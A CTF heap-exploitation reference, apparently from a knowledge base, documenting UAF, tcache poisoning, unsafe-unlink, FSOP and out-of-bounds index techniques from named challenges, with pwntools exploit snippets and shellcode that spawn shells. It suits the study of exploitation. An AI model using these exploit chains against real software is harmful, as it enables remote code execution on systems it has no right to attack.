# Heap Exploitation Techniques (Part 2)

Continuation of [heap-techniques.md](heap-techniques.md). Part 2 collects CTF-specific UAF, tcache, and custom-allocator variants drawn from individual writeups.

## Table of Contents
- [UAF Vtable Pointer Encoding Shell Argument (BCTF 2017)](#uaf-vtable-pointer-encoding-shell-argument-bctf-2017)
- [Uninitialized Chunk Residue Pointer Leak (picoCTF 2018)](#uninitialized-chunk-residue-pointer-leak-picoctf-2018)
- [tcache strcpy Null-Byte Overflow + Backward Consolidation (HITCON 2018)](#tcache-strcpy-null-byte-overflow--backward-consolidation-hitcon-2018)
- [Adjacent-Struct fn-Pointer Overflow for Libc Leak + GOT Overwrite (RITSEC 2018)](#adjacent-struct-fn-pointer-overflow-for-libc-leak--got-overwrite-ritsec-2018)
- [Hidden Menu Option 1337 for Tcache Poisoning (FireShell 2019)](#hidden-menu-option-1337-for-tcache-poisoning-fireshell-2019)
- [Tcache Double-Free + Fake _IO_FILE Vtable Stdout Hijack (BCTF 2018)](#tcache-double-free--fake-_io_file-vtable-stdout-hijack-bctf-2018)
- [Tcache-to-Fastbin Promotion Cross-Bin Attack (BCTF 2018)](#tcache-to-fastbin-promotion-cross-bin-attack-bctf-2018)
- [6-Bit Index OOB + written_bytes Accumulator for Fn-Pointer Increment (Codegate 2019)](#6-bit-index-oob--written_bytes-accumulator-for-fn-pointer-increment-codegate-2019)
- [IS_MMAPED Bit-Flip for Unsorted Bin Leak on Calloc'd Chunk (0CTF 2017)](#is_mmaped-bit-flip-for-unsorted-bin-leak-on-callocd-chunk-0ctf-2017)
- [Filename-Regex-Constrained Fastbin via LSB-Only Heap Pointer Overwrite (BSidesSF 2019)](#filename-regex-constrained-fastbin-via-lsb-only-heap-pointer-overwrite-bsidessf-2019)
- [Custom Allocator Unsafe Unlink to GOT (DEF CON Qualifier 2014)](#custom-allocator-unsafe-unlink-to-got-def-con-qualifier-2014)
- [Negative Vector Index to Fake Cpp Object Read and Write (L3akCTF 2025 Notes++)](#negative-vector-index-to-fake-cpp-object-read-and-write-l3akctf-2025-notes)

For FILE-structure (_IO_FILE) exploitation see [heap-fsop.md](heap-fsop.md). For the foundational houses (Apple 2, Einherjar, Orange, Spirit, Lore, Force), unsafe unlink, tcache stashing, and musl, see [heap-techniques.md](heap-techniques.md).
- [Revived Freed Buffer Aliased by a Same-Size Struct](#revived-freed-buffer-aliased-by-a-same-size-struct)

---

## UAF Vtable Pointer Encoding Shell Argument (BCTF 2017)

**Pattern:** After UAF, heap spray fills memory with `system()` addresses at a 3-byte offset. The vtable pointer address `0x??006873` encodes ASCII `"sh\x00"` at the object start, so calling `system()` through the vtable executes `system("sh")`.

```python
from pwn import *

# Heap spray: fill 16MB with system() address at offset +3
# Each spray chunk: 3 bytes padding + 8 bytes system_addr, repeated
spray_unit = b"\x00" * 3 + p64(system_addr)
spray_data = spray_unit * (0x1000000 // len(spray_unit))

# Trigger heap spray via application interface
for i in range(spray_count):
    alloc(spray_data[:chunk_size])

# UAF object at address 0xXX006873
# Bytes at object start: 73 68 00 XX = "sh\x00..."
# When vtable call dispatches: system(this) → system("sh")

# Trigger: free the target object, then invoke its virtual method
free(target_obj)
trigger_vtable_call(target_obj)  # calls system("sh")
```

**Key insight:** The vtable pointer value itself serves as the string argument to `system()`. By arranging the heap spray so objects land at addresses containing `0x6873` (ASCII "sh") in the low bytes, the object's address doubles as a valid shell command string. This eliminates the need for a separate controlled string — the pointer IS the argument.

**When to recognize:** UAF on a C++ object with virtual methods, where you control heap layout but not the exact content at the object's `this` pointer. If `system()` is called with `this` as the first argument (common in vtable dispatch), the object's address just needs to decode as a valid command string.

**References:** BCTF 2017

See [heap-fsop.md](heap-fsop.md) for FILE-structure (_IO_FILE) exploitation: fastbin stdout vtable hijack, _IO_buf_base null-byte overwrite, glibc 2.24+ vtable validation bypass, unsorted-bin attacks on stdin FILE fields, and related UAF/refcount bugs.

---

## Uninitialized Chunk Residue Pointer Leak (picoCTF 2018)

**Pattern:** A contact manager allocates a struct `{name, bio}` on the heap but only writes `name`, leaving `bio` uninitialized. After a delete-then-create cycle the new allocation reuses a chunk that still holds a stale pointer from a previous contact. The application's `print_contact()` dereferences `bio`, turning the leftover allocator residue into a controlled heap/libc read.

```c
struct contact { char *name; char *bio; };    // bio never zeroed

void create() {
    struct contact *c = malloc(sizeof *c);
    c->name = malloc(NAME_SZ);
    read_line(c->name, NAME_SZ);
    // bio left uninitialized!
}

void print(struct contact *c) { puts(c->bio); }   // leaks stale pointer target
```

```python
from pwn import *
io = process("./contacts")

# 1. Prime the heap: create a contact whose name chunk will later be reused
#    as the struct for the next contact.
io.sendline("create");  io.sendline("A" * 0x18)
io.sendline("delete 0")

# 2. Create a new contact — it grabs the previously freed chunk. The old
#    name bytes now live in the struct's `bio` field.
io.sendline("create");  io.sendline("B" * 0x10)

# 3. Print → leaks the residue as if it were a bio string.
io.sendline("print 0")
leak = u64(io.recvline().ljust(8, b"\x00"))
log.success(f"heap leak: {leak:#x}")
```

**Key insight:** Uninitialized fields are write-what-where primitives in reverse — the attacker does not choose *what* the field holds but can *place* chunks so that useful bytes end up in it. Target any struct field that is (a) read later without being written and (b) subject to chunk reuse. Common culprits: manually-written `malloc` + `read_line` pairs, C++ classes with members that skip initialisation in non-default constructors, and zero-allocated-then-partially-written caches.

**References:** picoCTF 2018 — Contacts, writeup 11585

---

## tcache strcpy Null-Byte Overflow + Backward Consolidation (HITCON 2018)

**Pattern:** `strcpy(dst, user_name)` appends a trailing NUL that falls one byte past the allocated chunk, clearing `PREV_INUSE` on the next chunk's size field. With a forged `prev_size`, `free()` triggers backward consolidation across a tcache-resident chunk, producing two overlapping heap regions. Splitting out a remainder chunk keeps main_arena pointers in the `fd`/`bk` of one of the overlapping allocations, giving an unsorted-bin-style libc leak in the tcache era.

```c
// Allocation pattern (glibc 2.27 tcache)
char *a = malloc(0xF8);            // victim 1
char *b = malloc(0x18);            // small header chunk with PREV_INUSE
strcpy(a, payload);                // 0xF8 bytes + '\0' overflows into b->size
```

```python
from pwn import *

io = process("./children_tcache")
libc = ELF("./libc-2.27.so")

# 1. Zero the 0xda memset residue with repeated smaller allocations.
for size in (0x70, 0x60, 0x50, 0x40):
    io.sendline("add"); io.sendline(str(size)); io.sendline(b"\x00" * size)

# 2. Set up two adjacent chunks:
io.sendline("add"); io.sendline("0xF8"); io.sendline(b"A" * 0xF8)     # victim 1
io.sendline("add"); io.sendline("0x18"); io.sendline(b"B" * 0x18)     # header

# 3. Free victim 1 into the smallbin (needs a > 0x408 sibling to bypass tcache).
io.sendline("add"); io.sendline("0x420"); io.sendline(b"X" * 0x420)
io.sendline("del 0")                         # smallbin → keeps libc fd/bk

# 4. Overflow via strcpy: clears PREV_INUSE, forges prev_size → backward consolidate
overflow = b"A" * 0xF0 + p64(0x100)           # fake prev_size
io.sendline("edit 1"); io.sendline(overflow)
io.sendline("del 1")                         # consolidate: now we overlap

# 5. Re-allocate the coalesced region and read the libc pointer that still
#    lives in the old fd/bk location.
io.sendline("add"); io.sendline("0x110"); io.sendline(b"P" * 0x10)
io.sendline("show 0")
leak = u64(io.recvline().strip().ljust(8, b"\x00"))
libc.address = leak - (libc.symbols["main_arena"] + 0x60)
log.success(f"libc base {libc.address:#x}")
```

**Key insight:** tcache bypasses most pre-2.27 consolidation tricks, but the `strcpy` null-byte overflow remains viable because it acts on the *next chunk's header*, not the current chunk's in-use flag. Combined with careful zeroing of glibc 2.26+ memset residue (the `0xda` pattern glibc uses on free), you can re-use classic off-by-one-null techniques even in a tcache world. The magic sizes are: large enough to skip the tcache (>0x408 for the freed chunk), small enough to land next to the overflow target.

**References:** HITCON CTF 2018 — Children Tcache, writeup 11929

---

## Adjacent-Struct fn-Pointer Overflow for Libc Leak + GOT Overwrite (RITSEC 2018)

**Pattern:** Go binary compiled with `cgo` places a name buffer immediately adjacent to a struct whose first field is a function pointer (C-style vtable). Overflowing the name field corrupts the next struct's function pointer. First overwrite → redirect the call to `puts(got['free'])` to leak libc. Second overwrite → point free's GOT entry at `system`, then free a chunk whose contents are `"/bin/sh"`.

```python
# 1. Leak libc
payload = b'A'*name_size + p64(puts_plt) + p64(pop_rdi_ret) + p64(free_got)
io.send(payload); io.recvuntil(b'name: '); libc = u64(io.recv(6).ljust(8, b'\x00'))

# 2. Overwrite free@GOT with system
libc_base = libc - libc_syms['puts']
io.send(b'A'*name_size + p64(libc_base + libc_syms['system']))

# 3. Free a chunk whose contents are "/bin/sh\x00"
io.sendline('/bin/sh')
io.sendline('delete 0')
```

**Key insight:** cgo binaries often have C-style structs next to Go-allocated buffers, so classic C-heap techniques still work against Go servers. Look for `GoString` + `char*` + function pointer patterns in the decompile; the layout is usually deterministic.

**References:** RITSEC CTF 2018 — Yet Another HR Management Framework, writeups 12283, 12287

---

## Hidden Menu Option 1337 for Tcache Poisoning (FireShell 2019)

**Pattern:** The visible menu caps allocations at a few chunks, but disassembly reveals an undocumented option (`1337`) that calls `malloc` and `edit` without updating the counter — effectively giving you unlimited allocations. Combined with a vanilla tcache UAF, this lets you flood the tcache, overwrite an entry's `fd` with a BSS target, and `malloc` arbitrary addresses.

```python
def hidden(sz, data):
    p.sendlineafter(b'>', b'1337')
    p.sendlineafter(b'size:', str(sz).encode())
    p.sendafter(b'data:', data)

free(0); free(1)
hidden(0x20, p64(bss_target))   # tcache fd → bss_target
_ = malloc(0x20)                # first chunk back
shell = malloc(0x20)            # returns bss_target
```

**Key insight:** Always dump the menu parser for undocumented branches before assuming a challenge is "rate-limited". Numeric options like `1337`, `9999`, `0xdead` are classic bypasses that the author ships to debug the challenge.

**References:** FireShell CTF 2019 — babyheap, writeup 12962

---

## Tcache Double-Free + Fake _IO_FILE Vtable Stdout Hijack (BCTF 2018)

**Pattern:** Small allocation budget, fastbin + tcache available. Double-free a fastbin chunk into the tcache, malloc to obtain a tcache entry that points at `_IO_2_1_stdout_`, then overwrite stdout's `vtable` pointer to a fake jump table where `_IO_file_overflow` → `system`. Next printf call executes `system("/bin/sh")`.

```python
# 1. Free A twice (bypasses fastbin double-free via tcache)
free(A); free(A)
# 2. Malloc returns A; write stdout addr as next fd
edit(A, p64(stdout))
# 3. Next malloc returns stdout
malloc()
malloc()  # returns &stdout
edit(stdout, fake_file_struct(vtable=fake_vt))
```

Fake vtable entry: slot for `_IO_file_overflow = system`.

**Key insight:** tcache skips fastbin safety checks, so a double-free directly into the tcache works without the usual size-field trickery. The resulting write-where primitive reaches `_IO_2_1_stdout_` in libc trivially.

**References:** BCTF 2018 — easiest, writeup 12489

---

## Tcache-to-Fastbin Promotion Cross-Bin Attack (BCTF 2018)

**Pattern:** Only ~2 allocations available — too few for a traditional tcache dup. Instead, fill tcache, overflow into fastbin, craft chunk whose header points inside a known structure. When fastbin allocation promotes back into tcache (after a future free), malloc returns the header address.

```python
for _ in range(7): free(tcache_chunks[_])   # fill tcache bin
free(fastbin_chunk)                         # goes to fastbin
edit(fastbin_chunk, p64(target_hdr))        # poison fastbin fd
# Drain tcache so next free of fastbin_chunk promotes:
for _ in range(7): malloc(size)
free(fastbin_chunk)                         # now lands in tcache
malloc(size)                                 # returns tcache head = target_hdr
```

**Key insight:** tcache and fastbin share size classes at certain boundaries; a chunk that starts in one often migrates to the other. Use that promotion as an additional reallocation step when budget is tight.

**References:** BCTF 2018 — three/houseofatum, writeups 12476, 12477

---

## 6-Bit Index OOB + written_bytes Accumulator for Fn-Pointer Increment (Codegate 2019)

**Pattern (archiver):** C++ compressor keeps a 48-element QWORD cache (`cached_qwords[48]`) but the cache-read/write opcodes accept a 6-bit index (0-63), giving OOB access into the surrounding object (`buf`, `buf_size`, `buf_offset_Q`, `written_bytes`, `print_uncomp_fsz`). All operations are QWORD-aligned so you cannot directly slice a function pointer; instead, abuse the unused `written_bytes` counter as a programmable offset accumulator to turn `print_uncomp_fsz` into `cat_flag()`.

```python
# OOB write primitives (a2 in [0, 0x3f]):
#   cache_qword(a2, k)            -> cached_qwords[a2] = buf[buf_off_Q - k]
#   save_cached_qword_to_comp(a2) -> buf[++off] = cached_qwords[a2]; written_bytes += 8

# 1. Preallocate buf so it is not realloc'd later (avoids data loss).
# 2. Save print_uncomp_fsz into buf via OOB save_cached_qword_to_comp(0x34).
# 3. Move it back into written_bytes via OOB cache_qword(0x33, 1).
# 4. Emit 0x38 cached QWORDs -> written_bytes += 0x38*8 == 0x1c0 (offset to cat_flag).
# 5. Save the now-incremented written_bytes into buf, then OOB write it back
#    on top of print_uncomp_fsz. Trigger an error path so main() calls it.
payload += save_cached_qword_to_comp(0x34)       # fn ptr -> buf
payload += cache_qword(0x33, 1)                  # buf -> written_bytes
payload += save_cached_qword_to_comp(0) * 0x38   # written_bytes += 0x1c0
payload += save_cached_qword_to_comp(0x33)       # written_bytes -> buf
payload += cache_qword(0x34, 1)                  # buf -> print_uncomp_fsz
```

**Key insight:** When OOB writes are QWORD-aligned but the target function sits only `N*0x10` bytes from an existing pointer, look for a process-local counter in the same struct that is incremented by a known stride. Treating that counter as an arithmetic shim turns an aligned-write primitive into a byte-precise pointer increment, bypassing PIE without ever leaking a code address.

**References:** Codegate CTF 2019 Preliminary — archiver, writeup 13014

---

## IS_MMAPED Bit-Flip for Unsorted Bin Leak on Calloc'd Chunk (0CTF 2017)

**Pattern (BabyHeap2017):** Heap overflow in a full-mitigation binary (Full RELRO, canary, NX, PIE, ASLR). `calloc` normally zeroes freshly-allocated chunks, blocking the classic unsorted-bin leak where fd/bk overlap reusable data. However, when the chunk's `IS_MMAPED` flag is set, glibc skips zeroing. Overflow the preceding chunk to flip `IS_MMAPED` on a freed unsorted-bin chunk, then re-allocate it with `calloc` — the arena pointers in fd/bk survive and leak libc.

```python
# Layout: A (0x80) | B (0x80 freed -> unsorted) | C (victim with overflow)
# Overflow from A into B's chunk header: set size |= IS_MMAPED (bit 1 of size field)
edit(A, b'A'*0x80 + p64(0) + p64(0x91 | 0x2))    # prev_size=0, size=0x91|IS_MMAPED

# calloc-reallocate B: because IS_MMAPED is set, calloc does NOT memset it.
# B's fd/bk still point to main_arena + 0x58 -> libc leak via view(B).
malloc(0x80)                   # returns B with libc pointer intact in first 16 bytes
libc_base = leak - main_arena_offset

# Follow-up: fastbin dup -> __malloc_hook -> one_gadget
```

**Key insight:** `calloc`'s zeroing is conditional on the allocator path. Setting `IS_MMAPED` via heap overflow tricks `calloc` into treating the reused chunk as freshly mmap'd and skipping `memset`, preserving any arena pointers previously written into fd/bk. A 2-bit metadata overwrite defeats the "calloc blocks leaks" assumption.

**References:** 0CTF 2017 Quals — babyheap, writeup 13262

---

## Filename-Regex-Constrained Fastbin via LSB-Only Heap Pointer Overwrite (BSidesSF 2019)

**Pattern (straw_clutcher):** File-server heap has a `RENAME` handler that length-checks `old_name` twice instead of `old_name`/`new_name`, giving a bounded heap overflow into the adjacent `file_t` (`filename[0x20]`, `file_size`, `data`, `free_option`, `prev_file`). Every filename must match `[A-Za-z0-9]+.[A-Za-z0-9]{3}`, which rules out full fastbin-fd overwrites — but the regex only sees the **first null-terminated string** stored in `filename`, so the bytes after a preserved null are unconstrained. Corrupt only the LSB of `prev_file` so it re-points to `file->data` (attacker-controlled), forging a fake chunk that enables double-free + fastbin attack on `__malloc_hook`.

```python
# 1. Leak libc/heap by overwriting file_size to huge value, then RETR dumps the heap.
# 2. Create file whose data bytes satisfy regex as a fake file_t chunk header.
pc.sendline('PUT EEE.EXE {}'.format(0x48))
pc.send(p64(0x4848482e484848) + p64(0)*4       # fake filename "HHH.HHH"
        + p64(0x68)                             # fake file_size
        + p64(heap + 0x250) + p64(0)            # fake data
        + p64(heap + 0x190))                    # fake prev_file
# 3. Produce two 0x70 freed chunks, then overwrite LSB of file->prev_file via rename:
pc.sendline('RENAME EEE.EXE ' + 'E'*7*8 + 'EEEEE.EXP')
# Only LSB of prev_file changes -> upper bytes preserved, LSB lands inside data.
# 4. DELE the forged entry -> double-free on 0x70 tcache/fastbin.
# 5. Classic fastbin poison onto __malloc_hook - 0x23, then trigger with PUT.
```

**Key insight:** When an overflow is byte-addressable but must pass a character-class filter, target only the LSB of heap-metadata pointers. Heap addresses share upper bytes across chunks, so a single attacker-controlled LSB relocates a pointer inside the same 256-byte window — enough to land it in a buffer you already control, bypassing regex/charset constraints that would reject a full 8-byte overwrite.

**References:** BSidesSF 2019 — straw_clutcher, writeup 13763

---

## Custom Allocator Unsafe Unlink to GOT (DEF CON Qualifier 2014)

**Pattern:** Non-glibc allocator with naive `free` — sets `mem[fd] = bk` (and symmetric `mem[bk+4] = fd`) without any safe-unlink consistency check. Overflow from the 10th chunk (0x104 bytes) corrupts chunk 11's `fd`/`bk` so that when chunk 9 is freed and chunk 11 becomes its "neighbour" during consolidation, the unlink writes `printf@GOT` → shellcode jump.

```python
from pwn import *
context(arch='i386', os='linux')

printf_got = 0x804c004
array_10_addr = 0x...   # leaked from banner output "loc=0xADDR"

payload  = p32(printf_got - 8)       # fake fd -> target = printf GOT (minus 8 for offset)
payload += p32(array_10_addr + 8)    # fake bk -> value = addr of shellcode jump
payload += b"\xeb\x08" + b"A"*8 + asm(shellcraft.sh())  # jmp +8; pad; shellcode
payload += b"A" * (260 - len(payload))
payload += p32(0)                    # next chunk's size field (prev_in_use = 0)
```

**Key insight:** Custom allocators almost never implement glibc's `fd->bk == chunk && bk->fd == chunk` safe-unlink check introduced in 2004. The classic `write-what-where` via `unlink(chunk)` applies verbatim — target GOT entries that will be called soon (printf, free, puts) and bake a short `jmp +8` over the 8-byte write slot into the shellcode. Validate the faked `size` field of the sentinel chunk so the allocator still consolidates instead of aborting.

**References:** DEF CON CTF Qualifier 2014 — heap, writeup 13953

## Revived Freed Buffer Aliased by a Same-Size Struct

Delta over the UAF variants above: when a revive command reactivates a freed object without allocating, request a buffer whose chunk size equals the object-struct malloc size so a new struct reuses it and the stale pointer aliases the struct.

- Date: 2026-12-04
- Challenge type: Remote 64-bit PIE heap menu with full RELRO and glibc 2.44; a revive command restores a freed buffer's active flag without reallocating it
- Symptom / obstacle: The menu had create, show, edit, free, revive, splice, and clear operations, but no direct heap metadata corruption or libc leak; the free left the buffer pointer and only cleared an active bit, while the revive operation set the bit again without allocating, and the object metadata struct came from a separate malloc(0x20).
- What failed and why: Assuming the new object's struct and data would be adjacent failed: the predicted struct address returned the large buffer's fill bytes. A C simulation of the same malloc/free order on this glibc 2.44 runtime showed an extra 0x300-byte chunk allocated at the first free (mechanism unproven; the observed chunk sat between the freed chunk and the next allocation), shifting the new object's data pointer by 0x300. Separately, the first FSOP attempt exited without a shell because the fake FILE left _lock NULL; glibc 2.44's flush path dereferences it, a requirement already documented in ctf-pwn/heap-techniques.md.
- What worked: Create object A with a 0x20-byte data request (chunk size 0x30), free it, and revive it so it is active with a dangling data pointer. Create object B: B's struct malloc(0x20) reuses A's freed chunk, so A's data pointer aliases B's struct. Show A to read B's flags, size, data pointer, and stamp and to leak B's heap data address. Edit A with 0x20 bytes to set B's size to 0x1000, data pointer to any target, stamp, and active bit; show B becomes arbitrary read and edit B becomes arbitrary write. For a libc leak, allocate a 0x500-byte buffer (chunk 0x510, above the tcache maximum), allocate a second object after it to avoid top consolidation, free and revive the big object, and show it: the unsorted-bin fd and bk leak a libc address. Verify the computed heap offset by reading the known big-object struct fields before using it. With arbitrary write, overwrite _IO_list_all with a fake FILE on the controlled heap buffer: vtable _IO_wfile_jumps, mode 1, wide_data with _wide_vtable->__doallocate = system, a writable _lock pointer, and the command string in the FILE's first bytes; quitting flushes and spawns a shell. The remote run printed the shell's id and read the flag; the flag value was not retained.
- Generalizable rule and prerequisites: When a revive command reactivates a freed object without allocating, request the buffer so its chunk size equals the object-struct malloc size; a later object's struct reuses that chunk and the stale show/edit pointer aliases the struct, so overwriting its size and data pointer gives arbitrary read/write. Free a buffer above the tcache maximum to leak libc from the unsorted bin, and verify computed heap offsets against known struct fields. Prerequisites: a revive path that sets the active bit without allocating, and show/edit handlers that trust the struct fields.

- Confirmed helpful uses:
  - 2026-12-05 | Remote heap-menu FSOP under seccomp: reused the stored fake-FILE layout notes (vtable _IO_wfile_jumps, _mode=1, _wide_vtable->__doallocate, valid writable _lock) to build an _IO_list_all overwrite that runs at exit; setcontext replaced system because execve was filtered | executed_payload: The fake FILE built from that layout flushed on menu exit, pivoted through setcontext into an open/read/write ROP chain, and printed the flag on three remote connections plus one independent lead reproduction; the same layout worked on the local build

[Verified evidence](../training/lessons/ctf-pwn/lessons.md#ctf-pwn-2026-12-04-revived-freed-buffer-aliased-by-same-size-struct-yields-arbi---revived-freed-buffer-aliased-by-same-size-struct-yields-arbitrary-read-and-write).

---

## Negative Vector Index to Fake Cpp Object Read and Write (L3akCTF 2025 Notes++)

**Pattern (Notes++):** A C++ note manager keeps a `std::vector<Note*>` with three classes (RandomNote, FixedNote, DynamicNote). The Set/Display/Delete handlers compare the user index to `std::ssize(vector)` with a signed `jge` and never check a lower bound, so a negative index reads a pointer before the vector buffer. Clang's vtable range check accepts only the four real class vtables, but a fake object that reuses a genuine vtable passes.

**Exploit chain (glibc 2.43: tcache count 16, no legacy fastbins):**

1. **PIE leak:** a `RandomNote` sits in a 0x20 chunk and its `string_view` is `{len at +8, data ptr at +16}`. Put a `DynamicNote` in a 0x30 chunk, fill tcache 0x30, free it, and reuse it unsplit for a `RandomNote` so its phrase pointer does not overlap `next->prev_size`. Free that plus the adjacent 0x20 `RandomNote` after filling tcache 0x20 to coalesce into a 0x50 unsorted chunk; a `FixedNote` takes the whole chunk, overwrites 8 array bytes of the header, and leaks the untouched phrase pointer -> PIE base.
2. **libc + heap leak:** a long `DynamicNote` buffer followed by a guard `FixedNote` is freed to unsorted; a `FixedNote` split from it exposes the largebin `bk` pointer (libc), and after overwriting 8 array bytes exposes a heap `fd_nextsize` self-pointer.
3. **Arbitrary read/write:** store a fake `DynamicNote` (DynamicNote vtable + crafted `std::string`) in a `FixedNote` 40-byte array, and aim a vector slot at it with index `-99` from a `DynamicNote` SSO buffer placed before the vector. Display = arbitrary read, Set Content (`getline`) = arbitrary write.
4. **Code execution:** read `libc environ`, scan the stack for the vector triple `(begin, end, cap)` to locate main's frame, write `cmd = "cat flag.txt"` into writable PIE padding, and overwrite main's saved RIP with `ret; pop rdi; ret; cmd; system`; exit triggers the chain.

**Key insight:** a signed compare against `vector::size` with no lower-bound check is a pointer-select primitive (`notes[-k]` reads any qword before the buffer); the vtable check only restricts the fake object to reusing a real class vtable. On modern glibc, plan chunk sizes around the 16-entry tcache and absent fastbins, and use `environ` plus the vector triple to find the saved return address without a stack leak.

**References:** L3akCTF 2025 - Notes++ (medium/hard).

**glibc 2.39 port (Ubuntu 24.04 image):** the tcache holds 7 entries and legacy fastbins still exist. Fill tcache 0x30/0x20, free an adjacent 0x30+0x20 pair and trigger `malloc_consolidate` via a large `getline` to get a coalesced 0x50 smallbin chunk; a `FixedNote` taking it leaks the PIE phrase pointer and the smallbin `bk` (libc + 0x203b60). Largebin `fd_nextsize` gives heap; aim the vector slot with a fresh SSO `DynamicNote` (here index -57). Pull offsets from the image libc with `ctf_docker.py libc <image> <dir>` and record the libc BuildID.
